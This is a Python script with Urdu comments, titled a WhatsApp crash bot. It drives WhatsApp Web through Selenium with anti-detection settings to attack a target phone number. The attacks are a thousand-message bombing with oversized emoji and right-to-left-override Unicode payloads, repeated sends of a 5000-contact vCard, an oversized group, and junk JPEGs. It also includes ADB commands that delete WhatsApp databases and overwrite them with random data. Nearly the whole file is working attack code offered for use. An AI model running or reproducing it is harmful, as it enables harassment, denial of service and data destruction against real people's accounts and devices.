# whatsapp_crash_bot.py
import pyautogui
import time
import random
import os
import subprocess
from selenium import webdriver
from selenium.webdriver.common.keys import Keys
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC

class WhatsAppCrashBot:
    def __init__(self, phone_number, method='message_bomb'):
        """
        :param phone_number: ٹارگٹ فون نمبر (بین الاقوامی فارمیٹ)
        :param method: حملے کا طریقہ
        """
        self.phone_number = phone_number
        self.method = method
        self.driver = None
        
        # کراش پیلوڈز
        self.crash_payloads = self.load_crash_payloads()
        
    def load_crash_payloads(self):
        """کراش کے لیے مخصوص پیلوڈز"""
        payloads = {
            'emoji_crash': [
                "🏴󠁧󠁢󠁥󠁮󠁧󠁿" * 1000,
                "️⃣" * 5000,
                "💣" * 10000
            ],
            
            'special_chars': [
                "‮" * 10000,  # Right-to-left override character
                "￰" * 5000,   # Special unicode
                "\u202e" * 10000  # Text reversal
            ],
            
            'vcard_payload': self.generate_vcard_payload(),
            
            'media_payload': [
                "corrupted_image.jpg",
                "oversized_video.mp4",
                "malformed_audio.mp3"
            ]
        }
        return payloads
    
    def generate_vcard_payload(self):
        """بڑی vCard فائل بنائیں"""
        vcard = "BEGIN:VCARD\nVERSION:3.0\n"
        
        # 5000 کنٹیکٹس کے ساتھ vCard
        for i in range(5000):
            vcard += f"N:Crash{i};Bot{i};;;\n"
            vcard += f"FN:Crash Bot {i}\n"
            vcard += f"TEL;TYPE=CELL:+{random.randint(1000000000, 9999999999)}\n"
            vcard += f"EMAIL:crash{i}@example.com\n"
            vcard += f"ADR:;;{i} Crash Street;Crash City;;{random.randint(10000, 99999)};Crash Country\n"
        
        vcard += "END:VCARD"
        
        # فائل میں محفوظ کریں
        with open("crash.vcf", "w", encoding="utf-8") as f:
            f.write(vcard)
        
        return ["crash.vcf"]
    
    def setup_selenium(self):
        """Selenium WebDriver سیٹ اپ کریں"""
        options = webdriver.ChromeOptions()
        
        # WhatsApp Web کی براؤزر سٹوریج لوڈ کریں
        options.add_argument("user-data-dir=C:/Users/User/AppData/Local/Google/Chrome/User Data")
        options.add_argument("profile-directory=Default")
        
        # اینٹی ڈٹیکشن
        options.add_argument("--disable-blink-features=AutomationControlled")
        options.add_experimental_option("excludeSwitches", ["enable-automation"])
        options.add_experimental_option('useAutomationExtension', False)
        
        self.driver = webdriver.Chrome(options=options)
        self.driver.get("https://web.whatsapp.com")
        
        # WhatsApp Web لوڈ ہونے کا انتظار کریں
        time.sleep(30)
    
    def find_and_open_chat(self):
        """چیٹ کو تلاش کریں اور کھولیں"""
        try:
            # سرچ باکس تلاش کریں
            search_box = WebDriverWait(self.driver, 20).until(
                EC.presence_of_element_located((By.XPATH, '//div[@contenteditable="true"][@data-tab="3"]'))
            )
            
            # فون نمبر سرچ کریں
            search_box.clear()
            search_box.send_keys(self.phone_number)
            time.sleep(3)
            search_box.send_keys(Keys.ENTER)
            time.sleep(5)
            
            return True
        except:
            return False
    
    def execute_message_bomb(self):
        """میسج بمبنگ حملہ"""
        print("[*] میسج بمبنگ شروع...")
        
        message_input = self.driver.find_element(By.XPATH, '//div[@contenteditable="true"][@data-tab="10"]')
        
        # 1000 میسجز بھیجیں
        for i in range(1000):
            payload = random.choice(self.crash_payloads['emoji_crash'] + self.crash_payloads['special_chars'])
            
            message_input.send_keys(payload)
            message_input.send_keys(Keys.ENTER)
            
            print(f"[+] میسج {i+1}/1000 بھیجا گیا")
            
            # وقفہ تاکہ detection سے بچیں
            time.sleep(random.uniform(0.1, 0.5))
            
            # ہر 100 میسجز کے بعد لمبا وقفہ
            if (i + 1) % 100 == 0:
                time.sleep(5)
    
    def execute_vcard_attack(self):
        """vCard حملہ"""
        print("[*] vCard حملہ شروع...")
        
        # اٹیچمنٹ بٹن پر کلک کریں
        attachment_btn = self.driver.find_element(By.XPATH, '//div[@title="Attach"]')
        attachment_btn.click()
        time.sleep(1)
        
        # vCard آپشن منتخب کریں
        vcard_option = self.driver.find_element(By.XPATH, '//input[@accept=".vcf"]')
        vcard_option.send_keys(os.path.abspath("crash.vcf"))
        time.sleep(3)
        
        # بھیجنے کے بٹن پر کلک کریں
        send_btn = self.driver.find_element(By.XPATH, '//span[@data-icon="send"]')
        send_btn.click()
        
        print("[+] بڑی vCard فائل بھیجی گئی")
        
        # متعدد بار بھیجیں
        for _ in range(10):
            time.sleep(2)
            send_btn.click()
    
    def execute_group_spam_attack(self):
        """گروپ سپیم حملہ"""
        print("[*] گروپ سپیم حملہ شروع...")
        
        # نیا گروپ بنائیں
        new_chat_btn = self.driver.find_element(By.XPATH, '//div[@title="New chat"]')
        new_chat_btn.click()
        time.sleep(2)
        
        # نیا گروپ بٹن
        new_group_btn = self.driver.find_element(By.XPATH, '//div[@title="New group"]')
        new_group_btn.click()
        time.sleep(3)
        
        # 257 کنٹیکٹس منتخب کریں (حد سے زیادہ)
        for i in range(257):
            # ہر کنٹیکٹ پر کلک کریں
            contacts = self.driver.find_elements(By.XPATH, '//div[@class="_1C2Q3"]')
            if i < len(contacts):
                contacts[i].click()
                time.sleep(0.1)
        
        # گروپ بنانے کے بٹن پر کلک کریں
        next_btn = self.driver.find_element(By.XPATH, '//span[@data-icon="arrow-forward"]')
        next_btn.click()
        time.sleep(2)
        
        # گروپ کا نام دیں
        group_name_input = self.driver.find_element(By.XPATH, '//div[@contenteditable="true"][@data-tab="10"]')
        group_name_input.send_keys("CRASH GROUP")
        time.sleep(1)
        
        # گروپ بنائیں
        create_btn = self.driver.find_element(By.XPATH, '//span[@data-icon="checkmark-medium"]')
        create_btn.click()
        
        print("[+] حد سے زیادہ اراکین والا گروپ بنایا گیا")
    
    def execute_database_corruption(self):
        """ڈیٹابیس کرپشن حملہ"""
        print("[*] ڈیٹابیس کرپشن حملہ شروع...")
        
        # WhatsApp ڈیٹا فولڈر کا پتہ
        whatsapp_paths = {
            'android': '/sdcard/Android/media/com.whatsapp/WhatsApp/',
            'ios': '/var/mobile/Containers/Data/Application/[APP-ID]/Documents/'
        }
        
        corruption_code = '''
        // Android کے لیے (ADB کے ذریعے)
        adb shell rm -rf /sdcard/Android/media/com.whatsapp/WhatsApp/Databases/*
        adb shell rm -rf /sdcard/Android/media/com.whatsapp/WhatsApp/.Shared/*
        
        // خراب فائلیں بنائیں
        adb shell dd if=/dev/urandom of=/sdcard/Android/media/com.whatsapp/WhatsApp/Databases/msgstore.db.crypt14 bs=1M count=100
        adb shell dd if=/dev/urandom of=/sdcard/Android/media/com.whatsapp/WhatsApp/Databases/wa.db bs=1M count=50
        '''
        
        return corruption_code
    
    def execute_media_crash(self):
        """میڈیا کراش حملہ"""
        print("[*] میڈیا کراش حملہ شروع...")
        
        # خراب تصاویر بنائیں
        self.create_corrupted_images()
        
        # اٹیچمنٹ بٹن
        attachment_btn = self.driver.find_element(By.XPATH, '//div[@title="Attach"]')
        
        for i in range(10):
            attachment_btn.click()
            time.sleep(1)
            
            # تصویر منتخب کریں
            image_input = self.driver.find_element(By.XPATH, '//input[@accept="image/*,video/mp4,video/3gpp,video/quicktime"]')
            image_input.send_keys(os.path.abspath(f"corrupt_{i}.jpg"))
            time.sleep(3)
            
            # بھیجیں
            send_btn = self.driver.find_element(By.XPATH, '//span[@data-icon="send"]')
            send_btn.click()
            time.sleep(2)
    
    def create_corrupted_images(self):
        """خراب تصاویر بنائیں"""
        from PIL import Image
        import struct
        
        for i in range(10):
            # بڑی سائز کی تصویر بنائیں (10000x10000)
            with open(f"corrupt_{i}.jpg", "wb") as f:
                # JPEG header
                f.write(b'\xFF\xD8\xFF\xE0\x00\x10JFIF\x00\x01\x01\x00\x00\x01')
                # خراب ڈیٹا
                f.write(os.urandom(5000000))  # 5MB خراب ڈیٹا
            
            print(f"[+] خراب تصویر بنائی: corrupt_{i}.jpg")
    
    def run_attack(self):
        """حملہ شروع کریں"""
        print(f"[*] WhatsApp کراش بوٹ شروع ہو رہا ہے...")
        print(f"[*] ٹارگٹ: {self.phone_number}")
        print(f"[*] طریقہ: {self.method}")
        
        try:
            # Selenium سیٹ اپ کریں
            self.setup_selenium()
            
            # چیٹ کھولیں
            if self.find_and_open_chat():
                print("[+] چیٹ کھولی گئی")
                
                # حملے کا طریقہ منتخب کریں
                if self.method == 'message_bomb':
                    self.execute_message_bomb()
                elif self.method == 'vcard':
                    self.execute_vcard_attack()
                elif self.method == 'group_spam':
                    self.execute_group_spam_attack()
                elif self.method == 'media_crash':
                    self.execute_media_crash()
                else:
                    # تمام حملے
                    self.execute_message_bomb()
                    time.sleep(5)
                    self.execute_vcard_attack()
                    time.sleep(5)
                    self.execute_group_spam_attack()
                
                print("[✓] حملہ مکمل ہوا")
                return True
            else:
                print("[!] چیٹ نہیں کھل سکی")
                return False
                
        except Exception as e:
            print(f"[!] خرابی: {str(e)}")
            return False
        finally:
            if self.driver:
                self.driver.quit()

# استعمال کی مثال
if __name__ == "__main__":
    # فون نمبر بین الاقوامی فارمیٹ میں
    target_number = "+1234567890"  # یہاں ٹارگٹ نمبر ڈالیں
    
    bot = WhatsAppCrashBot(
        phone_number=target_number,
        method='all'  # تمام حملے
    )
    
    bot.run_attack()
